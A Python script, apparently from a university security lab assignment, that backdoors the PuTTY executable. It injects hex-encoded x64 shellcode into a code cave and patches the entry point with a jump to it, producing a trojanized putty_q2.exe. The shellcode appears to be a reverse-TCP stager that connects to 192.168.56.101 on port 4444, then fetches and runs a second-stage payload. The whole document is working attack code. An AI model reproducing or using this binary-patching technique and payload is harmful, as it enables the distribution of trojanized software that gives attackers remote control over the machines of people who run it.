import struct

INPUT  = r"C:\Users\User\Desktop\Ahmad\University Work\Lab Tasks\Information Security Assignments\Bonus-Assignment#2\putty.exe"
OUTPUT = r"C:\Users\User\Desktop\Ahmad\University Work\Lab Tasks\Information Security Assignments\Bonus-Assignment#2\putty_q2.exe"

SHELLCODE = bytes.fromhex(
    "fc4883e4f0e8cc0000004151415052514831d265488b526056488b5218488b5220"
    "488b7250480fb74a4a4d31c94831c0ac3c617c022c2041c1c90d4101c1e2ed52"
    "488b522041518b423c4801d0668178180b020f85720000008b80880000004885"
    "c074674801d08b4818448b4020504901d0e35648ffc9418b34884d31c94801d6"
    "4831c0ac41c1c90d4101c138e075f14c034c24084539d175d858448b40244901"
    "d066418b0c48448b401c4901d0418b048841584801d041585e595a4158415941"
    "5a4883ec204152ffe05841595a488b12e94bffffff5d49be7773325f33320000"
    "41564989e64881eca00100004989e549bc0200115cc0a8386541544989e44c89"
    "f141ba4c772607ffd54c89ea68010100005941ba29806b00ffd56a0a415e5050"
    "4d31c94d31c048ffc04889c248ffc04889c141baea0fdfe0ffd54889c76a1041"
    "584c89e24889f941ba99a57461ffd585c0740a49ffce75e5e8930000004883ec"
    "104889e24d31c96a0441584889f941ba02d9c85fffd583f8007e554883c4205e"
    "89f66a404159680010000041584889f24831c941ba58a453e5ffd54889c34989"
    "c74d31c94989f04889da4889f941ba02d9c85fffd583f8007d2858415759680040"
    "000041586a005a41ba0b2f0f30ffd5575941ba756e4d61ffd549ffcee93cffff"
    "ff4801c34829c64885f675b441ffe7586a005949c7c2f0b5a256ffd5"
)

with open(INPUT, 'rb') as f:
    pe = bytearray(f.read())

OEP_RVA  = 0xBF894
OEP_FILE = 0xBEC94
CAVE_RVA  = 0xED000
cave_file = 0x400 + (CAVE_RVA - 0x1000)

# Write shellcode into cave
pe[cave_file:cave_file + len(SHELLCODE)] = SHELLCODE
print(f"[*] Shellcode written ({len(SHELLCODE)} bytes) at file 0x{cave_file:X}")

# Patch OEP with JMP to cave
jmp_to_cave = (CAVE_RVA - (OEP_RVA + 5)) & 0xFFFFFFFF
pe[OEP_FILE:OEP_FILE+5] = bytes([0xE9]) + struct.pack('<I', jmp_to_cave)
print(f"[*] OEP patched with JMP to cave")

with open(OUTPUT, 'wb') as f:
    f.write(pe)
print(f"[+] Saved: {OUTPUT}")